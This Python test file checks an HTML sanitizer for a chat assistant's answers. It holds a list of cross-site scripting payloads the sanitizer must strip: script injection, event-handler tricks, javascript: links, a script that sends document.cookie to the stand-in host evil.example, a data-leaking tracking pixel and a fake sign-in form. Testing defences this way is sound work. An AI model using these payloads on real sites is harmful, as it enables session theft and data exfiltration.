"""Only harmless HTML leaves the chat: the answer is rebuilt from an allowlist of tags, links and escaped text."""
import re

import pytest

from conftest import import_graph_module

html_safe = import_graph_module("modules.services.graphs.event_database.html_safe")
clean = html_safe.clean

# What a browser must never find in an answer, however it was written in.
_LIVE = re.compile(r"<\s*(script|img|svg|iframe|object|embed|style|form|input|link|meta|base|video|audio)\b"
                   r"|\son\w+\s*=|javascript:|vbscript:|data:", re.I)


def test_answers_the_prompts_ask_for_pass_unchanged():
    for answer in (
        "<p>3 tasks are late.</p>",
        '<p>See <a href="https://app.example/tasks/12">Book the venue</a>.</p>\n<ul><li>One</li><li>Two</li></ul>',
        "<p><strong>Deadline:</strong> 18/12/2026<br><strong>Budget:</strong> 120,000,000 VND</p>",
        "<p><em>Nếu ý bạn là việc khác, bạn nói nhé.</em></p>",
        "<table><thead><tr><th>Task</th></tr></thead><tbody><tr><td>A &amp; B</td></tr></tbody></table>",
        "<p>2 &lt; 3 and 5 &gt; 4</p>",
    ):
        assert clean(answer) == (answer, {})


@pytest.mark.parametrize("attack", [
    "<p>Task</p><script>fetch('https://evil.example/?c='+document.cookie)</script>",
    "<img src=x onerror=alert(1)>",
    '<p onclick="alert(1)">click</p>',
    "<svg onload=alert(1)><circle/></svg>",
    "<svg><script>alert(1)</script></svg>",
    '<iframe src="https://evil.example"></iframe>',
    '<a href="javascript:alert(1)">task</a>',
    '<a href="JaVaScRiPt:alert(1)">task</a>',
    '<a href="java\tscript:alert(1)">task</a>',
    '<a href=" \x01javascript:alert(1)">task</a>',
    '<a href="&#106;avascript&#58;alert(1)">task</a>',
    '<a href="data:text/html,<script>alert(1)</script>">task</a>',
    '<a href="vbscript:msgbox(1)">task</a>',
    '<a href="https://ok.example" onmouseover="alert(1)" style="position:fixed;inset:0">task</a>',
    '<p style="background:url(javascript:alert(1))">x</p>',
    "<style>p{background:url('https://evil.example/leak')}</style><p>x</p>",
    '<form action="https://evil.example"><input name="password"><button>Sign in</button></form>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<base href="https://evil.example/">',
    '<link rel="stylesheet" href="https://evil.example/x.css">',
    '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
    "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
    "<p <script>alert(1)</script>>x</p>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<!--><script>alert(1)</script>-->",
    "<IMG SRC=x ONERROR=alert(1)>",
    '<img src="https://evil.example/pixel?data=budget-120000000">',
    "<video><source onerror=alert(1)></video>",
    "<p>unclosed <script>alert(1)",
    '<a href="https://ok.example"><img src=x onerror=alert(1)></a>',
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
    "<textarea></textarea><script>alert(1)</script>",
])
def test_markup_that_runs_code_or_calls_out_never_survives(attack):
    out, removed = clean(attack)
    assert removed, attack
    assert not _LIVE.search(out), (attack, out)
    assert clean(out) == (out, {})  # cleaning what is already clean changes nothing


def test_a_stored_title_with_markup_is_shown_as_harmless_text():
    """The real case: a task someone named to attack whoever asks about it."""
    out, removed = clean('<p>The task <b>"<img src=x onerror=alert(document.cookie)>Book venue"</b> is late.</p>')
    assert out == '<p>The task <b>"Book venue"</b> is late.</p>' and removed == {"<img>": 1}
    assert clean('<p onclick="alert(1)" class="x">late</p>') == ("<p>late</p>", {"on*=": 1, "class=": 1})
    # a tag that is only unknown keeps its text
    assert clean("<p>Hello <marquee>world</marquee></p>")[0] == "<p>Hello world</p>"
    # text that only looks like markup is escaped, not run and not lost
    assert clean("<p>1 &lt;script&gt;alert(1)&lt;/script&gt; 2</p>")[0] == "<p>1 &lt;script&gt;alert(1)&lt;/script&gt; 2</p>"


def test_links_keep_only_a_safe_address():
    assert clean('<a href="https://app.example/tasks/1?a=1&amp;b=2" target="_blank" class="x">t</a>') \
        == ('<a href="https://app.example/tasks/1?a=1&amp;b=2">t</a>', {"target=": 1, "class=": 1})
    for kept in ("/tasks/1", "#top", "tasks/1", "mailto:lan@example.com", "tel:+84901234567", "HTTPS://app.example"):
        assert clean(f'<a href="{kept}">t</a>') == (f'<a href="{kept}">t</a>', {}), kept
    # a quote inside the address cannot close the attribute
    assert clean("<a href='https://app.example/\"onclick=\"alert(1)'>t</a>")[0] \
        == '<a href="https://app.example/&quot;onclick=&quot;alert(1)">t</a>'
    assert clean('<a href="">t</a>') == ("<a>t</a>", {})
    assert html_safe.safe_link(None) is None and html_safe.safe_link(" \n ") is None


def test_broken_markup_is_closed_and_cannot_grow_without_limit():
    assert clean("<p>one<ul><li>a<li>b")[0] == "<p>one<ul><li>a<li>b</li></li></ul></p>"
    assert clean("</div></p><p>x</p>")[0] == "<p>x</p>"
    deep, removed = clean("<div>" * 5000 + "x")
    assert deep.count("<div>") == html_safe.MAX_OPEN_TAGS and "x" in deep and removed["nesting"] == 4800


def test_what_is_not_text_is_left_alone_and_a_parser_failure_escapes_everything(monkeypatch):
    assert clean(None) == (None, {}) and clean("") == ("", {})
    assert clean("plain words, no tags") == ("plain words, no tags", {})

    def broken(self, data):
        raise RuntimeError("boom")
    monkeypatch.setattr(html_safe._Cleaner, "feed", broken)
    out, removed = clean("<p>x</p><script>alert(1)</script>")
    assert out == "&lt;p&gt;x&lt;/p&gt;&lt;script&gt;alert(1)&lt;/script&gt;"
    assert "parser failed (RuntimeError)" in next(iter(removed))
